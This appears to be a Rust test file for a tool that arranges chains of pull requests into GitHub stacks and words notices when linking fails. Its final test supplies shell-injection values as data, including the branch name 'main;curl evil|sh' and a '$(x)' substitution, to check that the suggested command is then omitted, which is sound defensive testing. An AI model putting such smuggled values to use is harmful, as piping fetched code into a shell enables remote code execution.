//! Stacks follow chains of open pull requests in graph order: one chain per
//! line, the first dependent of a fork, nothing for a single member, and a
//! new chain above a member that cannot be linked. Each record's place and
//! the notice of a stack the forge did not link follow from them.

use std::collections::HashSet;
use std::num::NonZeroU64;

use ag_forge::StackUnavailable;

use super::{
    NodeStack, NodeStackPlace, STACK_UNAVAILABLE_KEY_PREFIX, StackMember, node_stack_places,
    node_stacks, records_in_graph_order, stack_unavailable_key, stack_unavailable_notice,
};
use crate::test_support::graph_node;
use crate::{
    ExecutionGraph, ForgeKind, NodePullRequest, NodePullRequestState, SessionId, TaskWorktreeId,
};

/// Where a member's pull request stands in a table row.
#[derive(Clone, Copy)]
enum Pr {
    /// Open, with a display identifier.
    Open,
    /// Merged or closed.
    Gone,
    /// Open on the forge, but without a display identifier yet.
    Unnamed,
}

/// The worktree `id` of session `s`.
fn worktree(id: &str) -> TaskWorktreeId {
    TaskWorktreeId {
        session_id: "s".into(),
        worktree_id: id.into(),
    }
}

/// Member `id` based on worktree `base`, with its pull request in `pr`.
fn member(id: &str, base: Option<&str>, pr: Pr) -> StackMember {
    StackMember {
        base: base.map(worktree),
        display_id: (!matches!(pr, Pr::Unnamed)).then(|| format!("#{id}")),
        is_open: !matches!(pr, Pr::Gone),
        worktree: worktree(id),
    }
}

/// The stack of worktrees `ids`, bottom to top.
fn stack(ids: &[&str]) -> NodeStack {
    NodeStack {
        members: ids.iter().map(|id| worktree(id)).collect(),
    }
}

#[test]
fn stacks_follow_the_graph_shape() {
    // Arrange
    let cases: Vec<(&str, Vec<StackMember>, Vec<NodeStack>)> = vec![
        (
            "a line of three",
            vec![
                member("a", None, Pr::Open),
                member("b", Some("a"), Pr::Open),
                member("c", Some("b"), Pr::Open),
            ],
            vec![stack(&["a", "b", "c"])],
        ),
        (
            "a fork keeps its first dependent and leaves the second out",
            vec![
                member("a", None, Pr::Open),
                member("b", Some("a"), Pr::Open),
                member("c", Some("a"), Pr::Open),
                member("d", Some("c"), Pr::Open),
            ],
            vec![stack(&["a", "b"])],
        ),
        (
            "two separate lines",
            vec![
                member("a", None, Pr::Open),
                member("c", None, Pr::Open),
                member("b", Some("a"), Pr::Open),
                member("d", Some("c"), Pr::Open),
            ],
            vec![stack(&["a", "b"]), stack(&["c", "d"])],
        ),
        (
            "a merged bottom leaves the line above it",
            vec![
                member("a", None, Pr::Gone),
                member("b", Some("a"), Pr::Open),
                member("c", Some("b"), Pr::Open),
            ],
            vec![stack(&["b", "c"])],
        ),
        (
            "a closed middle ends the chain below it",
            vec![
                member("a", None, Pr::Open),
                member("b", Some("a"), Pr::Gone),
                member("c", Some("b"), Pr::Open),
                member("d", Some("c"), Pr::Open),
            ],
            vec![stack(&["c", "d"])],
        ),
        (
            "a member without a display identifier ends the chain",
            vec![
                member("a", None, Pr::Open),
                member("b", Some("a"), Pr::Unnamed),
                member("c", Some("b"), Pr::Open),
            ],
            Vec::new(),
        ),
        (
            "an unnamed middle starts a new chain above it",
            vec![
                member("a", None, Pr::Open),
                member("b", Some("a"), Pr::Unnamed),
                member("c", Some("b"), Pr::Open),
                member("d", Some("c"), Pr::Open),
            ],
            vec![stack(&["c", "d"])],
        ),
        (
            "a single node",
            vec![member("a", None, Pr::Open)],
            Vec::new(),
        ),
        (
            "a base outside the members starts a chain",
            vec![
                member("b", Some("x"), Pr::Open),
                member("c", Some("b"), Pr::Open),
            ],
            vec![stack(&["b", "c"])],
        ),
        (
            "a dependent listed before its base",
            vec![
                member("c", Some("b"), Pr::Open),
                member("d", Some("a"), Pr::Open),
                member("a", None, Pr::Open),
                member("b", Some("a"), Pr::Open),
            ],
            vec![stack(&["a", "d"])],
        ),
    ];

    for (name, members, expected) in cases {
        // Act
        let stacks = node_stacks(&members);

        // Assert
        assert_eq!(stacks, expected, "{name}");
    }
}

#[test]
fn malformed_members_give_no_stack() {
    // Arrange
    let cases: Vec<(&str, Vec<StackMember>)> = vec![
        (
            "a two-member cycle",
            vec![
                member("a", Some("b"), Pr::Open),
                member("b", Some("a"), Pr::Open),
            ],
        ),
        (
            "a member based on itself",
            vec![member("a", Some("a"), Pr::Open)],
        ),
        (
            "a repeated worktree counts once",
            vec![
                member("a", None, Pr::Open),
                member("a", Some("a"), Pr::Open),
            ],
        ),
        ("no members", Vec::new()),
    ];

    for (name, members) in cases {
        // Act
        let stacks = node_stacks(&members);

        // Assert
        assert_eq!(stacks, Vec::new(), "{name}");
    }
}

/// The record of worktree `id` of node `id`, based on worktree `base`, in
/// `state` on `forge`, numbered `#<id>` once it is not only pushed.
fn record(
    id: &str,
    base: Option<&str>,
    state: NodePullRequestState,
    forge: ForgeKind,
) -> NodePullRequest {
    let is_found = state != NodePullRequestState::Pushed;

    NodePullRequest {
        worktree: worktree(id),
        generation: 1,
        graph_id: "g".into(),
        node_id: id.into(),
        state,
        problem: None,
        remote_name: "origin".into(),
        head_branch: format!("wt/s-{id}"),
        base_branch: base.map_or_else(|| "main".into(), |base| format!("wt/s-{base}")),
        base_worktree: base.map(worktree),
        intended_commit: None,
        pushed_commit: None,
        display_id: is_found.then(|| format!("#{id}")),
        forge_kind: is_found.then_some(forge),
        web_url: is_found.then(|| format!("https://github.com/o/r/pull/{id}")),
        title: None,
        status_summary: None,
        is_draft: true,
        stack_number: None,
        last_refreshed_at: None,
        created_at: 1,
        updated_at: 1,
    }
}

/// An open GitHub record of worktree `id` based on worktree `base`.
fn open(id: &str, base: Option<&str>) -> NodePullRequest {
    record(id, base, NodePullRequestState::Open, ForgeKind::GitHub)
}

/// The places `records` give, by worktree id, when the forge linked the
/// worktrees `unnumbered` without a number.
fn places_of(records: &[NodePullRequest], unnumbered: &[&str]) -> Vec<(String, NodeStackPlace)> {
    let records = records.iter().collect::<Vec<_>>();
    let unnumbered = unnumbered
        .iter()
        .map(|id| worktree(id))
        .collect::<HashSet<_>>();
    let mut places = node_stack_places(&records, &unnumbered)
        .into_iter()
        .map(|(worktree, place)| (worktree.worktree_id, place))
        .collect::<Vec<_>>();
    places.sort_by(|left, right| left.0.cmp(&right.0));

    places
}

/// One case of placing records: its name, the records in graph order, and
/// the place each worktree id gets.
type PlaceCase = (
    &'static str,
    Vec<NodePullRequest>,
    Vec<(&'static str, NodeStackPlace)>,
);

#[test]
fn each_record_is_placed_against_its_graphs_stacks() {
    // Arrange
    let mut linked = open("b", Some("a"));
    linked.stack_number = Some(7);
    let mut linked_bottom = open("a", None);
    linked_bottom.stack_number = Some(7);
    let cases: Vec<PlaceCase> = vec![
        (
            "a linked line",
            vec![linked_bottom, linked],
            vec![
                ("a", NodeStackPlace::Stack(7)),
                ("b", NodeStackPlace::Stack(7)),
            ],
        ),
        (
            "an unlinked line keeps the bases the host set",
            vec![open("a", None), open("b", Some("a"))],
            vec![("a", NodeStackPlace::Alone), ("b", NodeStackPlace::HandSet)],
        ),
        (
            "a fork leaves its second dependent and what builds on it out of the line",
            vec![
                open("a", None),
                open("b", Some("a")),
                open("c", Some("a")),
                open("d", Some("c")),
            ],
            vec![
                ("a", NodeStackPlace::Alone),
                ("b", NodeStackPlace::HandSet),
                ("c", NodeStackPlace::LeftOut),
                ("d", NodeStackPlace::LeftOut),
            ],
        ),
        (
            "a dependent of a merged base is set by hand",
            vec![
                record("a", None, NodePullRequestState::Merged, ForgeKind::GitHub),
                open("b", Some("a")),
            ],
            vec![("a", NodeStackPlace::Alone), ("b", NodeStackPlace::HandSet)],
        ),
        (
            "a dependent not opened yet has nothing to say",
            vec![
                open("a", None),
                record(
                    "b",
                    Some("a"),
                    NodePullRequestState::Pushed,
                    ForgeKind::GitHub,
                ),
            ],
            vec![("a", NodeStackPlace::Alone), ("b", NodeStackPlace::Alone)],
        ),
        (
            "GitLab has no stacks",
            vec![
                record("a", None, NodePullRequestState::Open, ForgeKind::GitLab),
                record(
                    "b",
                    Some("a"),
                    NodePullRequestState::Open,
                    ForgeKind::GitLab,
                ),
            ],
            vec![
                ("a", NodeStackPlace::Alone),
                ("b", NodeStackPlace::NoStacks),
            ],
        ),
    ];

    for (name, records, expected) in cases {
        // Act
        let places = places_of(&records, &[]);

        // Assert
        let expected = expected
            .into_iter()
            .map(|(id, place)| (id.to_string(), place))
            .collect::<Vec<_>>();
        assert_eq!(places, expected, "{name}");
    }
}

#[test]
fn a_member_stands_for_its_record() {
    // Arrange
    let merged = record(
        "b",
        Some("a"),
        NodePullRequestState::Merged,
        ForgeKind::GitHub,
    );

    // Act
    let open_member = StackMember::of(&open("a", None));
    let merged_member = StackMember::of(&merged);

    // Assert
    assert_eq!(open_member, member("a", None, Pr::Open));
    assert_eq!(merged_member, member("b", Some("a"), Pr::Gone));
}

#[test]
fn records_come_in_the_order_the_graph_lists_their_nodes() {
    // Arrange
    let graph = ExecutionGraph {
        id: "g".into(),
        nodes: vec![
            graph_node("c", "s"),
            graph_node("a", "s"),
            graph_node("shared", "s"),
            graph_node("b", "s"),
        ],
        revision: NonZeroU64::MIN,
        session_id: SessionId::from("s"),
    };
    let mut other_graph = open("b", None);
    other_graph.graph_id = "other".into();
    let gone_node = open("gone", None);
    let records = vec![
        open("a", None),
        other_graph,
        open("b", Some("a")),
        gone_node,
        open("c", Some("a")),
    ];

    // Act
    let ordered = records_in_graph_order(&graph, &records)
        .into_iter()
        .map(|record| (record.node_id.as_str(), record.graph_id.as_str()))
        .collect::<Vec<_>>();

    // Assert
    assert_eq!(ordered, [("c", "g"), ("a", "g"), ("b", "g")]);
}

#[test]
fn each_place_has_its_wording() {
    // Arrange
    let cases = [
        (NodeStackPlace::Alone, None),
        (NodeStackPlace::Stack(7), Some("stack 7")),
        (NodeStackPlace::HandSet, Some("base set by hand")),
        (
            NodeStackPlace::LeftOut,
            Some("not in a stack: GitHub stacks are a line"),
        ),
        (
            NodeStackPlace::NoStacks,
            Some("GitLab has no stacks; the merge request targets the branch it builds on"),
        ),
    ];

    for (place, expected) in cases {
        // Act
        let wording = place.wording();

        // Assert
        assert_eq!(wording.as_deref(), expected, "{place:?}");
    }
}

#[test]
fn a_stack_the_forge_did_not_link_is_noticed_with_the_command_by_address() {
    // Arrange
    let urls = [
        "https://github.com/o/r/pull/1",
        "https://github.com/o/r/pull/2",
    ];
    let cases = [
        (
            StackUnavailable::ExtensionMissing,
            "stack-unavailable:extension-missing",
            "the `gh stack` extension is not installed",
        ),
        (
            StackUnavailable::NotEnabled,
            "stack-unavailable:not-enabled",
            "stacks are not enabled for this repository",
        ),
        (
            StackUnavailable::ForgeNotSupported,
            "stack-unavailable:forge-not-supported",
            "this forge has no stacks",
        ),
        (
            StackUnavailable::Refused {
                reason: "no `stacks` here".into(),
            },
            "stack-unavailable:refused",
            "`gh stack link` refused: no 'stacks' here",
        ),
    ];

    for (reason, key, wording) in cases {
        // Act
        let notice = stack_unavailable_notice(&reason, "main", &urls);

        // Assert
        assert_eq!(stack_unavailable_key(&reason), key);
        assert!(key.starts_with(STACK_UNAVAILABLE_KEY_PREFIX));
        assert_eq!(
            notice,
            format!(
                "Could not link the pull requests into a GitHub stack ({wording}). Their bases \
                 are set by hand. To link them yourself: `gh stack link --base main \
                 https://github.com/o/r/pull/1 https://github.com/o/r/pull/2`."
            )
        );
    }
}

#[test]
fn a_chain_linked_without_a_number_is_in_a_stack_while_open() {
    // Arrange: `a` and `b` were linked without a number; `c` is left out
    // and `d`'s pull request merged since.
    let records = vec![
        open("a", None),
        open("b", Some("a")),
        open("c", Some("a")),
        record(
            "d",
            Some("b"),
            NodePullRequestState::Merged,
            ForgeKind::GitHub,
        ),
    ];

    // Act
    let places = places_of(&records, &["a", "b", "c", "d"]);

    // Assert
    assert_eq!(
        places,
        [
            ("a".to_string(), NodeStackPlace::Unnumbered),
            ("b".to_string(), NodeStackPlace::Unnumbered),
            ("c".to_string(), NodeStackPlace::LeftOut),
            ("d".to_string(), NodeStackPlace::Alone),
        ]
    );
    assert_eq!(
        NodeStackPlace::Unnumbered.wording().as_deref(),
        Some("in a stack")
    );
}

#[test]
fn a_branch_or_address_a_shell_could_misread_leaves_the_command_out() {
    // Arrange
    let plain = "https://github.com/o/r/pull/1";
    let cases = [
        ("main;curl evil|sh", [plain, plain]),
        ("ma`in", [plain, plain]),
        ("-main", [plain, plain]),
        ("", [plain, plain]),
        ("main", [plain, "https://github.com/o/r/pull/2 $(x)"]),
    ];

    for (base, urls) in cases {
        // Act
        let notice = stack_unavailable_notice(&StackUnavailable::NotEnabled, base, &urls);

        // Assert
        assert_eq!(
            notice,
            "Could not link the pull requests into a GitHub stack (stacks are not enabled for \
             this repository). Their bases are set by hand.",
            "{base:?} {urls:?}"
        );
    }
}
